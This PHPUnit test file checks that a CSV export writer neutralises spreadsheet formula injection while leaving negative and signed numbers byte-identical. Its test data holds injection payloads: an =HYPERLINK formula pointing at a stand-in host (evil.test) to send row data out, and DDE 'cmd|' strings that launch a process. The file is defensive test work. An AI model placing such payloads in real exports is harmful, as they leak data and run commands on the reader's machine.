<?php

namespace Tests\Unit\Metrics;

use App\Support\Metrics\FigureCsv;
use Tests\TestCase;

/**
 * THE CSV WRITER DOES NOT HAND A SPREADSHEET A FORMULA, AND DOES NOT TURN A NUMBER INTO TEXT.
 * =================================================================================================
 *
 * BOTH HALVES ARE THE TEST. A formula guard is three lines and the dangerous way to write it is a
 * blanket one: Excel evaluates a cell beginning with `-`, so guarding every `-` would quote every
 * NEGATIVE MONEY CELL this writer produces and make it text -- which is the identical failure
 * (`=SUM()` stops working) that `FigureCsv` strips bidi isolates to avoid. A fix for one disclosure
 * defect that introduces another is this file's whole reason for existing, so every assertion comes
 * in a pair: the hostile string is neutralised AND the numeric string is byte-identical.
 *
 * WHY IT IS IN THE WRITER AND NOT IN THE CALLERS. `FigureCsv`'s docblock and
 * `FigureCsvEscapingTest::test_no_exported_label_can_begin_with_a_formula_character` both used to
 * say the label prefix was the only guard and that "any future caller that writes an unprefixed
 * value into the label column reopens it". Both were describing a caller that ALREADY EXISTED --
 * `CustomReportCsv::rows()` writes a grouping key, a merchant-typed product or category name, into
 * column 1 with no prefix -- and `ANA-003`(c) added three more. Four callers is where "each needs
 * its own guard" becomes four copies of one rule.
 *
 * THE THREAT IS WITHIN ONE TENANT AND IS STILL REAL: a staff member or a supplier feed names a
 * product, and the OWNER opens the file. `=HYPERLINK` exfiltrates the row; the `cmd|` DDE form
 * starts a process. Neither needs another tenant to be involved.
 */
class FigureCsvFormulaGuardTest extends TestCase
{
    /** @return list<list<string>> the rendered file, BOM stripped, parsed back into rows */
    private function parse(array $rows): array
    {
        $body = FigureCsv::render($rows);

        $this->assertStringStartsWith("\u{FEFF}", $body, 'The BOM is what makes Excel read Arabic.');

        $handle = fopen('php://temp', 'r+');
        fwrite($handle, substr($body, strlen("\u{FEFF}")));
        rewind($handle);

        $parsed = [];

        while (($row = fgetcsv($handle, 0, ',', '"', '')) !== false) {
            $parsed[] = $row;
        }

        fclose($handle);

        return $parsed;
    }

    public function test_the_premise_that_a_merchant_typed_name_reaches_this_writer_unprefixed(): void
    {
        $source = (string) file_get_contents(base_path('app/Support/Reports/CustomReportCsv.php'));

        $this->assertStringContainsString('$line = [$row[\'label\']];', $source,
            'This test exists because an UNPREFIXED caller exists. If the custom report stops '
            . 'writing a bare grouping key into column 1, re-read whether the guard is still '
            . 'load-bearing before relaxing anything -- the three ANA-003(c) exports also write '
            . 'bare product, category and carrier names.');
    }

    /**
     * @dataProvider hostileCells
     */
    public function test_a_cell_a_spreadsheet_would_evaluate_is_neutralised(string $hostile): void
    {
        $parsed = $this->parse([['Figure', 'Value'], [$hostile, '1']]);

        $this->assertSame("'" . $hostile, $parsed[1][0], sprintf(
            'The cell %s reaches a spreadsheet as a formula. The leading apostrophe is what both '
            . 'Excel and LibreOffice read as "the rest of this cell is text"; it is visible in some '
            . 'readers, which is the accepted cost against a formula running on the reader\'s '
            . 'machine.',
            var_export($hostile, true)
        ));
    }

    public static function hostileCells(): array
    {
        return [
            'equals' => ['=1+1'],
            'hyperlink' => ['=HYPERLINK("https://evil.test?x="&A1,"Click")'],
            'at sign' => ['@SUM(A1)'],
            'dde through minus' => ["-cmd|'/c calc'!A1"],
            'dde through plus' => ['+cmd|\'/c calc\'!A1'],
            'leading tab' => ["\t=1+1"],
            'leading carriage return' => ["\r=1+1"],
            'minus then letter' => ['-HYPERLINK("x","y")'],
        ];
    }

    /**
     * @dataProvider numericCells
     */
    public function test_a_number_is_written_through_unchanged(string $numeric): void
    {
        $parsed = $this->parse([['Figure', 'Value'], ['Payments received', $numeric]]);

        $this->assertSame($numeric, $parsed[1][1], sprintf(
            'The numeric cell %s was quoted. A guard that touches a number makes it TEXT, so '
            . '=SUM() over the column fails -- the same defect this writer strips bidi isolates to '
            . 'prevent, reintroduced by the fix for a different one.',
            var_export($numeric, true)
        ));
    }

    public static function numericCells(): array
    {
        return [
            'negative money' => ['-1,240.00'],
            'negative with no separator' => ['-5.00'],
            'negative fraction' => ['-0.5'],
            'explicit positive' => ['+5'],
            'explicit positive decimal' => ['+5.25'],
            'bare decimal point' => ['-.5'],
            'plain integer' => ['1240'],
            'percentage' => ['98.4'],
        ];
    }

    public function test_the_guard_reads_every_column_and_not_only_the_first(): void
    {
        $parsed = $this->parse([['a', '=2+2', 'b', '@x']]);

        $this->assertSame(['a', "'=2+2", 'b', "'@x"], $parsed[0],
            'A formula in any column is a formula. The label column is not special here.');
    }

    public function test_an_existing_well_formed_row_set_renders_byte_identically(): void
    {
        /*
         * THE REGRESSION ARM. These are the cell shapes the analytics, platform, settlement and
         * custom-report row sets really produce -- a translated label, a formatted amount, a
         * period phrase, a disclosure sentence, a date range, an em-dashed breakdown label, a
         * negative amount and the `Not available` words. If the guard touched any of them, every
         * file this writer has ever produced would change, and the two assertions above would
         * still pass.
         */
        $rows = [
            ['Figure', 'Value', 'Period', 'What this leaves out'],
            ['Payments received', '1,240.00', 'last 30 days', 'Paid orders only. Held at limited precision.'],
            ['Estimated gross profit', '-312.50', '1 Feb 2026 .. 28 Feb 2026', 'No cost price is recorded for 3 products.'],
            ['Referring pages — ev\\"il.test', '5', 'last 30 days', 'Page views, not people.'],
            ['Repeat purchase', 'Not available', 'right now', ''],
            ['Devices — Mobile — 4 stores', '18', 'last 7 days', 'Counts sessions.'],
            [''],
        ];

        $expected = "\u{FEFF}" . implode('', [
            "Figure,Value,Period,\"What this leaves out\"\n",
            "\"Payments received\",\"1,240.00\",\"last 30 days\",\"Paid orders only. Held at limited precision.\"\n",
            "\"Estimated gross profit\",-312.50,\"1 Feb 2026 .. 28 Feb 2026\",\"No cost price is recorded for 3 products.\"\n",
            "\"Referring pages — ev\\\"\"il.test\",5,\"last 30 days\",\"Page views, not people.\"\n",
            "\"Repeat purchase\",\"Not available\",\"right now\",\n",
            "\"Devices — Mobile — 4 stores\",18,\"last 7 days\",\"Counts sessions.\"\n",
            "\n",
        ]);

        $this->assertSame($expected, FigureCsv::render($rows),
            'A cell that was already safe must render exactly as it did before the guard.');
    }

    public function test_an_empty_cell_is_still_an_empty_cell(): void
    {
        $parsed = $this->parse([['', 'x']]);

        $this->assertSame(['', 'x'], $parsed[0],
            'CustomReportCsv writes `[\'\']` as a spacer row and a blank hint cell is common. '
            . 'Prefixing an empty cell would put a stray apostrophe in every file.');
    }

    public function test_an_integer_or_a_null_still_writes_what_fputcsv_wrote_for_it(): void
    {
        /*
         * THE CAST IS NEW AND MUST BE INVISIBLE. `fputcsv` accepted ints and nulls from these row
         * builders before the guard and still must; `(string) 5` is `5` and `(string) null` is the
         * empty string, which is exactly what it wrote for them.
         */
        $parsed = $this->parse([[5, null, 1.5, true]]);

        $this->assertSame(['5', '', '1.5', '1'], $parsed[0]);
    }
}
